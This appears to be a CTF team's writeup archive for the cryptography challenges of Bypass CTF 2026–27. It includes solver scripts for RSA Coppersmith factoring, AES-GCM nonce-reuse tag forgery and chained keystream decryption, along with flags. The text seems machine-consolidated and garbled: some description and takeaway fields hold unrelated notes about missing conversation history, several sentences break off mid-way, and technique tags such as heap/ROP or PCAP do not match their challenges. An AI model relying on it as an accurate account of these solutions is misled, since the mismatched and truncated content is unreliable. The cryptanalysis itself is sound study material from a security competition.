# Team NotSoSad — Bypass CTF 2026–27 Complete Writeup Archive

- **Team:** NotSoSad
- **Event:** Bypass CTF 2026–27
- **Unique Challenges Solved:** 73
- **Total Points:** 12080 pts (12100 gross − 20 hint deduction)
- **Final Rank:** #72

---

## Cryptography

### Cordyceps Transmission

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Challenge Description
> Cordyceps Transmission > Points: 150 > Author: `jasuskixd` > > A terminal recovered from an abandoned Cordyceps research site contains fragments of a Firefly dispatch that never

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Cryptography/cordyceps transmission/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/cordyceps%20transmission)
- **Key Artifacts:** `Cordyceps_Transmission(1).dat`, `Cordyceps_Transmission.dat`, `ciphertext.bin`, `decrypt_archive.py`, `header.json`

## Challenge Overview & Key Insight
Cordyceps Transmission > Points: 150 > Author: `jasuskixd` > > A terminal recovered from an abandoned Cordyceps research site contains fragments of a Firefly dispatch that never reached its destination. The communication channel suffered repeated failures, leaving damaged symbols and incomplete records throughout the transmission.

**Recon & Observations:** Analyzed provided Cryptography artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview `Cordyceps_Transmission.dat` is a two-layer error-correction and cryptographic-chaining container: 1. Outer `SPC9` container: An ASCII/JSON metadata header describing 11 distinct error-correcting / channel-coding records whose concatenated decoded bytes form a hex token. That token derives a key stream (`SHA256` + `HMAC-SHA256` counter mode) used to XOR-decrypt and `zlib`-decompress an embedded 109,567-byte JSON archive. 2.

1. BYPASS CTF 2026 — Recovered Technical Writeups: > Note: Platform submission/acceptance status is not present in the available conversation history.
2. Challenge Description: > Cordyceps Transmission > Points: 150 > Author: `jasuskixd` > > A terminal recovered from an abandoned Cordyceps research site contains fragments of a Firefly dispatch t
3. Solution: #### Challenge Overview `Cordyceps_Transmission.dat` is a two-layer error-correction and cryptographic-chaining container: 1. Outer `SPC9` container: An ASCII/JSON metada
4. C. Missing Information: The following items were not present in the available conversation history and may need to be added manually when consolidating the final team submission: 1. Challenge Ca

## Key Commands / Script
```python
[0: Extended Hamming] OK: 9 bytes, max_d=1, dists=[1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1]
   [1: BCH-like cyclic] OK: 9 bytes, max_d=2, dists=[1, 1, 1, 1, 2, 1, 2, 1, 1, 2, 1]
   [2: Binary Golay] OK: 9 bytes, max_d=3, dists=[3, 2, 2, 3, 1, 3]
   [3: Reed Muller] OK: 9 bytes, max_d=7, dists=[5, 6, 5, 4, 5, 7, 4, 2, 1, 1, 6, 2]
   [4: Unstructured linear] OK: 9 bytes, max_d=3, dists=[2, 2, 3, 3, 2, 2, 1, 1]
   [5: Convolutional] OK: 18 bytes, cost=7, steps=146
   [6: F257] n=27, k=14, t=5, required>= 24
   [6: F257] OK: 14 bytes, errs=5
   [7: Quaternary majority] OK: 12 bytes, max_diff=2
   [8: Product parity tiles] OK: 12 bytes, flips=[(1, 1), (0, 0), (1, 2), (2, 3), (2, 0), (3, 3)]
   [9: Canonical prefix] OK: 12 bytes
   [10: Punctured parity] OK: 16 bytes

   Recovered 129 bytes total.
   Token: 1e0c6282174bf2487dbecff6bda7a8f1a667dcb8376a0231f5b236fd5500d26c8d2115560c9c2b897be02f8a93626c09b52f02e4d4509a016f0986cb094be7e315b18e8725264b5c71c5126792f01631e13548243f7528bef97a705bba559331ee3d12adf75360868b11f3887f559a7e409314e6efd0bb97e70f9ecdb95ea95272
   Decompressed size: 109567 (expected 109567)
   SHA256: 8ab3dcc5c6620ac22b1a7fd756e170e586fa17bc1f6ab835d7c7678522a2270a
   Match : True
   Saved to: /home/gulshan/.gemini/antigravity/brain/300abda6-cd06-4f1e-9e5c-6866f1dad869/scratch/recovered_payload.bin
```

## Verified Flag
```text
BYPASS_CTF{4_wh15p3r_5urv1v3d_7h3_5p0r35}
```

## Takeaway
The following items were not present in the available conversation history and may need to be added manually when consolidating the final team submission: 1.

---

### Ferrite Cathedral

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 250
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Challenge Description
> Ferrite Cathedral (250 pts) > Author: `jasuskixd` > Beneath an abandoned hospital lies the sealed transcript of a forgotten Firefly experiment. Its researchers never returned. >

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Cryptography/ferrite cathedral/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/ferrite%20cathedral)
- **Key Artifacts:** `Ferrite_Cathedral.json`, `cache.json`, `calibration.json`, `chain_verification.txt`, `decrypt_folio.py`

## Challenge Overview & Key Insight
Ferrite Cathedral (250 pts) > Author: `jasuskixd` > Beneath an abandoned hospital lies the sealed transcript of a forgotten Firefly experiment. Its researchers never returned. > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Ferrite_Cathedral.zip` (826.5 KB), containing a single file: `Ferrite_Cathedral.json` (1,490,447 bytes).

**Recon & Observations:** Analyzed provided Cryptography artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview `Ferrite_Cathedral.json` encodes an initial noisy polynomial-based dispatch recovery problem followed by a 61-entry sequential cryptographic archive. Each archive entry is decrypted by XORing its hex-encoded ciphertext with a `SHAKE256` keystream keyed by the domain string `"FC"`, the 1-based big-endian 32-bit sequence number, and the UTF-8 canonical answer from the previous stage, then inflating the result with `zlib`.

1. Challenge Description: > Ferrite Cathedral (250 pts) > Author: `jasuskixd` > Beneath an abandoned hospital lies the sealed transcript of a forgotten Firefly experiment. Its researchers never re
2. Solution: #### Challenge Overview `Ferrite_Cathedral.json` encodes an initial noisy polynomial-based dispatch recovery problem followed by a 61-entry sequential cryptographic archi
3. C. Missing Information: - Official platform category label for `Ferrite Cathedral` (the prompt did not include a category header). - Live challenge URL (none was provided; the challenge was supp

## Key Commands / Script
```python
import json, hashlib, struct, zlib

with open("Ferrite_Cathedral/Ferrite_Cathedral.json") as f:
    DATA = json.load(f)

ENTRIES = DATA["archive"]["entries"]
DISPATCH = "DISPATCH-25D0FD8734BF3B6409507403047B838CF947AA98237AC0F2"

def decrypt_entry(seq, prev):
    ct = bytes.fromhex(ENTRIES[seq - 1])
    ks = hashlib.shake_256(b"FC" + struct.pack(">I", seq) + prev.encode("utf-8")).digest(len(ct))
    pt = bytes(a ^ b for a, b in zip(ct, ks))
    return json.loads(zlib.decompress(pt).decode("utf-8"))
```

## Verified Flag
```text
BYPASS_CTF{ferrite_cathedral_37dce52831380bc71f42511bdab8c12c}
```

## Takeaway
- Official platform category label for `Ferrite Cathedral` (the prompt did not include a category header). - Live challenge URL (none was provided; the challenge was supplied as a local ZIP archive).

---

### Firefly Archive

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** RSA, GF(2) / Linear Algebra, ELF / Binary RE

## Challenge Description
> Firefly Archive > 200 > Author: jasuskixd > Deep inside an abandoned FEDRA research facility, the Fireflies discovered two encrypted archives documenting the same Cordyceps mutat

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Cryptography/firefly archive/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/firefly%20archive)
- **Key Artifacts:** `challenge.py`, `cremona_recovery.log`, `extract_jets.py`, `firefly-archive.zip`, `firefly-original-solvers.zip`

## Challenge Overview & Key Insight
Firefly Archive > 200 > Author: jasuskixd > Deep inside an abandoned FEDRA research facility, the Fireflies discovered two encrypted archives documenting the same Cordyceps mutation. Something changed between the recordings. Hidden within their disagreement lies the last surviving secret.

**Recon & Observations:** Analyzed provided Cryptography artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview The challenge publishes two moment archives (`vellum` and `glass`) derived from a Galois-invariant configuration of 21 2-jets over $K = \mathbb{F}_p[i]$, where $p = 2^{31} - 1 = 2147483647$. Both archives share the same underlying 21 intersection points and first-order slopes, but differ in their second-order curvatures (`curve_a` vs. `curve_b`).

1. Challenge Description: > Firefly Archive > 200 > Author: jasuskixd > Deep inside an abandoned FEDRA research facility, the Fireflies discovered two encrypted archives documenting the same Cordy
2. Solution: #### Challenge Overview The challenge publishes two moment archives (`vellum` and `glass`) derived from a Galois-invariant configuration of 21 2-jets over $K = \mathbb{F}
3. Transpose to find pivot rows among row_mons: Ht = [[H[i][j] for i in range(len(row_mons))] for j in piv_cols] rank2, piv_rows = mat_rank_and_pivots_mod_p(Ht) assert rank2 == rank
4. Basis monomials for columns and rows: C = [col_mons[j] for j in piv_cols] R = [row_mons[i] for i in piv_rows] assert max(a + b for a, b in R) + max(a + b for a, b in C) + 1 <= DEGREE H_RC =...
5. Polynomial arithmetic over F_p: def poly_trim(f): while f and f[-1] == 0: f.pop() return f def poly_add(a, b): n = max(len(a), len(b)) res = [( (a[i] if i < len(a) else 0) + (b[i] if i < len(b)...

## Key Commands / Script
```python
import itertools
import hashlib
import hmac
import json
import random
from pathlib import Path
from jet_spec import K, P, key_for
from challenge import cross, normalize, line_through, intersect, transform_jet, transform_quadratic_jet

ZERO, ONE = K(0), K(1)

def json_to_jet(arr):
    return tuple(K(a, b) for a, b in arr)

def inv3(M):
    """Inverse of a 3x3 matrix over K."""
    a, b, c = M[0]
    d, e, f = M[1]
    g, h, i = M[2]
    det = a*(e*i - f*h) - b*(d*i - f*g) + c*(d*h - e*g)
    if not det:
        raise ValueError("Singular 3x3")
    inv_d = det.inverse()
    return [
        [(e*i - f*h)*inv_d, (c*h - b*i)*inv_d, (b*f - c*e)*inv_d],
        [(f*g - d*i)*inv_d, (a*i - c*g)*inv_d, (c*d - a*f)*inv_d],
        [(d*h - e*g)*inv_d, (b*g - a*h)*inv_d, (a*e - b*d)*inv_d],
    ]

def mat3_mul(A, B):
    return [[sum((A[i][k]*B[k][j] for k in range(3)), ZERO) for j in range(3)] for i in range(3)]

def mat3_vec(A, v):
    return tuple(sum((A[i][k]*v[k] for k in range(3)), ZERO) for i in range(3))

def k_nullspace(A):
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{second_order_descent_7497eb5d25611640406119fd7a02f154}
```

## Takeaway
1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the request prompt but not attached to this conversation. Formatting was applied directly from the structure specified in Section 3. 2.

---

### Forbidden Signal

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** AES-GCM

## Challenge Description
> Approach-First Cryptanalysis: AES-GCM Nonce-Reuse Forbidden Attack over GF(2^128), GHASH Key Recovery & Authentication Tag Forgery

## Artifact / Resource Link
- **Status:** `Remote / Reference Only (No local binary)`

## Challenge Overview & Key Insight
Forbidden Signal demonstrates the classic AES-GCM Forbidden Attack (Joux, 2006) caused by reusing a 12-byte nonce across multiple authenticated encryptions. The artifact D:\Downloads\transmissions.json (432 bytes) provides two 16-byte ciphertext/tag pairs ((ct1, tag1), (ct2, tag2)) encrypted under the same 12-byte nonce with empty AAD, alongside a third target transmission (target_aad = 'checkpoint-clear-signal',...

**Recon & Observations:** Read-only triage of D:\Downloads\transmissions.json confirms a 432-byte UTF-8 JSON file (SHA-256 4bf8553d97272de5271848a8f319e22015bc268c94b1c38b42a3e6c43738e812). Per the challenge specification, the flag is directly BYPASS_CTF{<forged tag, lowercase hex, no spaces>}}—requiring no remote decryption server, since AES-GCM nonce reuse compromises authentication (GHASH key H and E_K(J0)) completely offline.

## Step-by-Step Approach / Exploit / Math
Both recovered parameters were verified algebraically against the original pairs: recomputing tag1 and tag2 from H = e2032769e3f7a4366054554d6d02e010 and E_K(J0) = 16c50c5ddd77686e7710f2d7c3f07bf1 matches transmissions.json byte-for-byte. Evaluating GHASH over target_aad ('checkpoint-clear-signal') and target_ct (48 bytes) yields 053407e2800721e405e47803e978b8a6, confirming BYPASS_CTF{053407e2800721e405e47803e978b8a6}.

1. Executive Summary: Forbidden Signal demonstrates the classic AES-GCM Forbidden Attack (Joux, 2006) caused by reusing a 12-byte nonce across multiple authenticated encryptions. The artifact D:\Downloa
2. Triage & Format Clarification: Read-only triage of D:\Downloads\transmissions.json confirms a 432-byte UTF-8 JSON file (SHA-256 4bf8553d97272de5271848a8f319e22015bc268c94b1c38b42a3e6c43738e812).
3. Verification Notes: Both recovered parameters were verified algebraically against the original pairs: recomputing tag1 and tag2 from H = e2032769e3f7a4366054554d6d02e010 and E_K(J0) = 16c50c5ddd77686e
4. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): AES-GCM Nonce Reuse, GF(2^128) Key Recovery & Tag Forgery.
5. Lessons Learned & Hardening: Enforce Unique Nonces: Never reuse a nonce/IV under the same AES-GCM key; a single collision exposes both the GHASH authentication key H and the counter-0 mask E_K(J0),...

## Verified Flag
```text
BYPASS_CTF{053407e2800721e405e47803e978b8a6}
```

## Takeaway
Enforce Unique Nonces: Never reuse a nonce/IV under the same AES-GCM key; a single collision exposes both the GHASH authentication key H and the counter-0 mask E_K(J0), enabling arbitrary tag forgery.

---

### Half a Key

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** AES-GCM, Lattice / LLL, Coppersmith, RSA

## Challenge Description
> Other CTF conversations are not included in this recovery batch: their full solving records are not present in this thread. Their solutions should be consolidated separately, not i

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Cryptography/Half a key/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/Half%20a%20key)
- **Key Artifacts:** `cipher_recovered.json`, `cipher_search.log`, `identify_cipher.py`, `leak.json`, `recover_rsa.py`

## Challenge Overview & Key Insight
Other CTF conversations are not included in this recovery batch: their full solving records are not present in this thread. Their solutions should be consolidated separately, not inferred from challenge names or incomplete conversation summaries.

**Recon & Observations:** Other CTF conversations are not included in this recovery batch: their full solving records are not present in this thread. Their solutions should be consolidated separately, not inferred from challenge names or incomplete conversation summaries.

## Step-by-Step Approach / Exploit / Math
Other CTF conversations are not included in this recovery batch: their full solving records are not present in this thread. Their solutions should be consolidated separately, not inferred from challenge names or incomplete conversation summaries.

1. BYPASS CTF 2026 — Recovered Technical Writeups: Online Round Recovery scope: this conversation and its accompanying transcript
2. A. Challenge Recovery Summary: Other CTF conversations are not included in this recovery batch: their full solving records are not present in this thread.
3. 1. Half a key: Points: 150 Author: Jack Sparrow
4. Challenge Description: > A courier's keybox uses RSA-1024 to wrap a radio key. During a supply raid you recovered the public modulus, the public exponent, the wrapped (encrypted) key material,
5. Solution: #### Challenge Overview The challenge combines partial disclosure of an RSA prime with symmetric encryption. Given the upper bits of prime `p` and the RSA modulus `N = pq

## Key Commands / Script
```python
from sympy import Matrix, Poly, symbols, gcd
N=69222243016175957101543187920208475243958492932826462965740547978978324690143676716545102387905289145046843242080269259776070129671004195508303497828854944413324704343284232305479702860805172836950510856780871699912799637500765037572742788928344957978688906024347940808717853263258394520221376233257591146087
a=7212671156148854390667666473692023028287141217499783485378228203843011996401424340187910658974180568346737666824415317305525779502885529739986484802355200
X=2**200
print('bits',N.bit_length(),a.bit_length(), 'alignment',a%X, flush=True)
from math import comb
m=4;t=4;n=m+t
rows=[]
for i in range(m):
 rows.append([N**(m-i)*comb(i,j)*a**(i-j)*X**j if j<=i else 0 for j in range(n)])
for k in range(t):
 rows.append([comb(m,j-k)*a**(m-(j-k))*X**j if k<=j<=k+m else 0 for j in range(n)])
print('lll',flush=True)
import sympy.polys.matrices.lll as lllmod
lllmod.mfloor=lambda x: x.numerator//x.denominator
B=Matrix(rows).lll()
print('lll done',flush=True)
x=symbols('x')
for row in B.tolist():
 poly=Poly(sum(int(c//X**i)*x**i for i,c in enumerate(row)),x)
 print('roots',flush=True)
 for r in poly.ground_roots():
  p=a+int(r)
  if 1<p<N and N%p==0:
   q=N//p
   d=pow(65537,-1,(p-1)*(q-1))
   print('p=',p,'q=',q,'d=',d,'x=',r,sep='\n')
   c=int('d43f54a229109eba13cf5298069df68fb4ddd9bb4cefe4030c74068f87f98c74f28ef4c527e8ede572b276310a',16)
   v=pow(c,d,N); print(v.to_bytes((v.bit_length()+7)//8,'big'))
   quit()
```

## Verified Flag
```text
BYPASS_CTF{c0ppersm1th_sees_th3_h4lf_y0u_h1d}
```

## Takeaway
The description, exact input parameters, commands, code excerpts, terminal outputs and flag above were recovered from the available solving conversation. The attachment corroborates the factorization but does not provide the successful flag decryption.

---

### Marlene's Ledger

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 100
- **Difficulty:** Easy
- **Techniques:** RSA, GF(2) / Linear Algebra, RANSAC, PCAP / Network

## Challenge Description
> A Firefly researcher left Marlene a notebook filled with field measurements and partially damaged mathematical records. Some observations are consistent while others seem to have

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Cryptography/marlene's ledger/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/marlene%27s%20ledger)
- **Key Artifacts:** `Marlenes_Ledger.json`, `repair_ledger.py`

## Challenge Overview & Key Insight
A Firefly researcher left Marlene a notebook filled with field measurements and partially damaged mathematical records. Some observations are consistent while others seem to have been deliberately obscured. The last note was protected by the results of the earlier experiments, leaving its contents hidden after the laboratory was abandoned.

**Recon & Observations:** Analyzed provided Cryptography artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview The challenge is a sequential chain of 1 calibration stage plus 23 mathematical/cryptographic field notes guarding a 24th final page containing the flag. Every page is encrypted with a keystream derived from the exact canonical answer of the preceding record. Because each decrypted page is validated against its declared SHA-256 digest before advancing, any error immediately halts the chain and every solved step is cryptographically verified.

1. BYPASS CTF 2026 (Online Round) — Recovered Technical Writeups: > Documentation Scope: Recovered strictly from the available conversation history, solver scripts, and recorded terminal outputs.
2. 1. Marlene's Ledger: - Author: `jasuskixd` - Points: `100` - Category: Cryptography (not explicitly labeled in the prompt; inferred from challenge content)
3. Challenge Description: > A Firefly researcher left Marlene a notebook filled with field measurements and partially damaged mathematical records. Some observations are consistent while others se
4. Solution: #### Challenge Overview The challenge is a sequential chain of 1 calibration stage plus 23 mathematical/cryptographic field notes guarding a 24th final page containing th
5. ... sequentially through ...: ``` #### Result Flag: `BYPASS_CTF{m3rcy_w45_n3v3r_4_num83r}`

## Key Commands / Script
```python
import json, hashlib, hmac, base64, zlib, struct

def decrypt_page(n, prev_answer, data, salt_bytes):
    page = data['notebook']['pages'][n - 1]
    assert page['number'] == n
    key = hashlib.sha256(prev_answer.encode('utf-8') + salt_bytes).digest()
    ct = base64.b64decode(page['body'])
    ks = bytearray()
    c = 0
    while len(ks) < len(ct):
        ks.extend(hmac.new(key, struct.pack('>HI', n, c), hashlib.sha256).digest())
        c += 1
    pt_comp = bytes(a ^ b for a, b in zip(ct, ks))
    pt = zlib.decompress(pt_comp)
    assert hashlib.sha256(pt).hexdigest() == page['sha256']
    return pt.decode('utf-8')
```

## Verified Flag
```text
BYPASS_CTF{m3rcy_w45_n3v3r_4_num83r}
```

## Takeaway
The following items are not available in the recovered conversation/environment and should be verified or supplied manually if needed for the final team submission: 1.

---

### Number Station

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** RSA, Heap / ROP Pwn

## Challenge Description
> An old transmitter still broadcasts on a dead frequency. Every cycle it repeats the same three numbers and a burst of static: a modulus, a generator, and a public value from a Di

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Cryptography/number station/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/number%20station)
- **Key Artifacts:** `beacon.json`, `reconstruction-results.json`, `solve.py`, `solver-output.txt`

## Challenge Overview & Key Insight
An old transmitter still broadcasts on a dead frequency. Every cycle it repeats the same three numbers and a burst of static: a modulus, a generator, and a public value from a Diffie-Hellman exchange nobody ever finished. Whoever set up that beacon never rotated the modulus. Whoever picked it never checked what it was made of. > > Find the private value behind the public one. The static decodes with it.

**Recon & Observations:** An old transmitter still broadcasts on a dead frequency. Every cycle it repeats the same three numbers and a burst of static: a modulus, a generator, and a public value from a Diffie-Hellman exchange nobody ever finished. Whoever set up that beacon never rotated the modulus. Whoever picked it never checked what it was made of. > > Find the private value behind the public one. The static decodes with it.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview This challenge uses a weak Diffie–Hellman configuration. Given a prime modulus `p`, generator `g`, and public value `A`, the objective is to recover the private exponent `a` satisfying `g^a ≡ A (mod p)`, then use it to decrypt the flag. The original solution reports successful recovery using the Pohlig–Hellman discrete logarithm algorithm, followed by SHA-256-based key derivation and AES-128-CTR decryption.

1. number station: Points: 200 Author: Jack Sparrow Category: Cryptography — Discrete Logarithm / Diffie–Hellman
2. Challenge Description: > An old transmitter still broadcasts on a dead frequency. Every cycle it repeats the same three numbers and a burst of static: a modulus, a generator, and a public value
3. Solution: #### Challenge Overview This challenge uses a weak Diffie–Hellman configuration. Given a prime modulus `p`, generator `g`, and public value `A`, the objective is to recov

## Key Commands / Script
```python
{
  "p": 60318045121614546593021883313670108271157273163644184521633933675026858969899505377780765944262144602742253929362598566489320461597691684005270862278069288699,
  "g": 2,
  "A": 49789990698175047260201700301668023410387965614621160643426675111883325144751157675358586591427310260710809775781824459573802839794132244606992685191479866225,
  "flag_ciphertext": "277587599634f885b30e094967d0cf4595dc4161b0f2a7ee52583857e2722e03c6ad883f9a39bc5636bc20b25490ab90"
}
```

## Verified Flag
```text
BYPASS_CTF{sm00th_ord3rs_sp1ll_th3_wh0le_s3cr3t}
```

## Takeaway
#### Challenge Overview This challenge uses a weak Diffie–Hellman configuration. Given a prime modulus `p`, generator `g`, and public value `A`, the objective is to recover the private exponent `a` satisfying `g^a ≡ A (mod p)`, then use it to decrypt the...

---

### Obsidian Lattice

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Challenge Description
> Obsidian Lattice > Points: 200 > Author: jasuskixd > > The Fireflies concealed the results of a failed expedition in the records of an isolated research facility. Years later, th

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Cryptography/obisidian lattice/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/obisidian%20lattice)
- **Key Artifacts:** `Obsidian_Lattice.json`, `solver-output.txt`

## Challenge Overview & Key Insight
Obsidian Lattice > Points: 200 > Author: jasuskixd > > The Fireflies concealed the results of a failed expedition in the records of an isolated research facility. Years later, the archive has resurfaced. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Obsidian_Lattice.zip` (946 KB; uploaded as `media_1798378753569_2c312f86.zip`) - Contains `Obsidian_Lattice.json` (1,704,484 bytes, SHA-256:...

**Recon & Observations:** Analyzed provided Cryptography artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview `Obsidian_Lattice.json` encodes a 55-entry chained encrypted archive (`archive.entries`, 1-based sequence numbers `1..55`). Each entry is encrypted using a stream cipher keyed by the domain tag `"OL"`, the big-endian 32-bit sequence number, and the previous entry's plaintext output, then compressed with `zlib`. The challenge proceeds in two major phases: 1.

1. Challenge Description: > Obsidian Lattice > Points: 200 > Author: jasuskixd > > The Fireflies concealed the results of a failed expedition in the records of an isolated research facility. Years
2. Solution: #### Challenge Overview `Obsidian_Lattice.json` encodes a 55-entry chained encrypted archive (`archive.entries`, 1-based sequence numbers `1..55`). Each entry is encrypte
3. C. Missing Information: 1. Official challenge category: The challenge prompt listed the title (`Obsidian Lattice`), points (`200`), author (`jasuskixd`), and description, but did not state the o

## Key Commands / Script
```python
Stream 0:
     S(x) = [18030, 35466, 38278, 33672, 33913, 28522, 30318, 30332, 35192, 26747]
     R(x) = [41376, 34107, 44339, 52532, 45296, 61381, 20797, 29912, 47508, 42420, 62227, 15355, 64378, 36321, 55772, 25739, 39897, 5662, 63399]
   Stream 1:
     S(x) = [242, 24519, 49615, 53021, 22170, 13739, 52687, 2047, 40799, 3073]
     R(x) = [13721, 444, 59069, 21883, 44588, 57015, 7552, 11333, 26475, 41596, 65325, 48857, 7525, 22456, 27518, 38142, 32571, 18735, 15519]
```

## Verified Flag
```text
BYPASS_CTF{obsidian_lattice_585116ffe1087faf5185db9c00b2f23a}
```

## Takeaway
1. Official challenge category: The challenge prompt listed the title (`Obsidian Lattice`), points (`200`), author (`jasuskixd`), and description, but did not state the official CTF category label. 2.

---

### Palimpsest

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** AES-GCM, RSA, ELF / Binary RE, Heap / ROP Pwn

## Challenge Description
> This recovery covers the identifiable solved challenge in the PALIMPSEST conversation. Other conversations are separate recovery batches and are not represented as solved here with

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Cryptography/palimpsest/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/palimpsest)
- **Key Artifacts:** `final.json`, `flag.enc`, `machine.json`, `palimpsest.zip`, `palimpsest_replay.py`

## Challenge Overview & Key Insight
This recovery covers the identifiable solved challenge in the PALIMPSEST conversation. Other conversations are separate recovery batches and are not represented as solved here without attributable evidence. The category is inferred from the challenge's cryptographic mechanism; the original platform category label and official challenge ordering are unavailable. Numbering is local to this document.

**Recon & Observations:** This recovery covers the identifiable solved challenge in the PALIMPSEST conversation. Other conversations are separate recovery batches and are not represented as solved here without attributable evidence. The category is inferred from the challenge's cryptographic mechanism; the original platform category label and official challenge ordering are unavailable. Numbering is local to this document.

## Step-by-Step Approach / Exploit / Math
This recovery covers the identifiable solved challenge in the PALIMPSEST conversation. Other conversations are separate recovery batches and are not represented as solved here without attributable evidence. The category is inferred from the challenge's cryptographic mechanism; the original platform category label and official challenge ordering are unavailable. Numbering is local to this document. The previous year's official writeup was consulted for its presentation structure only.

1. A. Challenge Recovery Summary: This recovery covers the identifiable solved challenge in the PALIMPSEST conversation.
2. Challenge Description: > An old field cipher machine turned up in an archive, together with a stack of its traffic. The wiring diagram survived in full — but the page of the manual that describ
3. Solution: #### Challenge Overview PALIMPSEST is a stateful wheel-cipher reconstruction challenge. The machine's public wiring was supplied, but its wheel-stepping algorithm was mis
4. C. Missing Information: The historical conversation and supplied result were preserved without accessing or modifying live challenge infrastructure, re-solving the challenge, or inventing missin
5. D. Documentation Status: Solved — Partial Documentation. The flag and successful mechanism are documented, but complete executable reproducibility requires the original files, script, and authent

## Key Commands / Script
```python
cf5a01829d3798f5aa400ffe779433dd11a128ddff99298025cd948fa9ddac7d
```

## Verified Flag
```text
BYPASS_CTF{the_quill_remembers_which_way_it_last_turned}
```

## Takeaway
Solved — Partial Documentation. The flag and successful mechanism are documented, but complete executable reproducibility requires the original files, script, and authentication parameters.

---

### Salt Lake Cipher

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** AES-GCM, Lattice / LLL, RSA, GF(2) / Linear Algebra

## Challenge Description
> Salt Lake Cipher > 150 > Author: jasuskixd > > In the final days of the Firefly hospital, a researcher concealed a confidential report inside an unusual laboratory notebook. The

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Cryptography/salt lake cipher/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/salt%20lake%20cipher)
- **Key Artifacts:** `Salt_Lake_Cipher.json`, `inner-solver-output.txt`, `outer-solver-output.txt`

## Challenge Overview & Key Insight
Salt Lake Cipher > 150 > Author: jasuskixd > > In the final days of the Firefly hospital, a researcher concealed a confidential report inside an unusual laboratory notebook. The surviving pages contain mathematical observations that appear unrelated, yet each experiment was part of a deliberate sequence.

**Recon & Observations:** Analyzed provided Cryptography artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview `Salt Lake Cipher` is a three-stage chained cryptanalytic puzzle: 1. Stage 1 — Outer Laboratory Notebook (`A01`–`A44` → Page 45): 44 sequential mathematical/cryptanalytic puzzles encrypted under an HMAC-SHA256 counter-mode stream cipher. Each page's key is `SHA256(canonical_json(prev_result))`. Page 45 reveals an ASCII archive token used to decrypt and zlib-inflate `sealed_archive` into `Salt Lake Cipher.json` (106,681 bytes). 2.

1. Challenge Description: > Salt Lake Cipher > 150 > Author: jasuskixd > > In the final days of the Firefly hospital, a researcher concealed a confidential report inside an unusual laboratory note
2. Solution: #### Challenge Overview `Salt Lake Cipher` is a three-stage chained cryptanalytic puzzle: 1. Stage 1 — Outer Laboratory Notebook (`A01`–`A44` → Page 45): 44 sequential ma
3. C. Missing Information: 1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not present in `.user_uploaded/` or the scratch directory. Formatting follo

## Key Commands / Script
```python
[+] Folio 18.0 (Integer Lifts): 22,-24,29,20,-4,-1,10,-11
[+] Folio 18.1 (Latent Channel): 789|GAGDCDEAGCGAEAGDDCGAGCGAEGAGCBDAGCGAGCBFFCDAEAAGCGGAEGAGAEGAGAEEAGAGAEGEAEGAAEDCDAEEGAGAEEAGCBAEGAEEGGCHCDEAGAEHBFGC

[!!!] FOLIO 19 (TERMINAL FLAG):
BYPASS_CTF{7h3_7ru7h_5urv1v35_7h3_f1r3}
```

## Verified Flag
```text
BYPASS_CTF{7h3_7ru7h_5urv1v35_7h3_f1r3}
```

## Takeaway
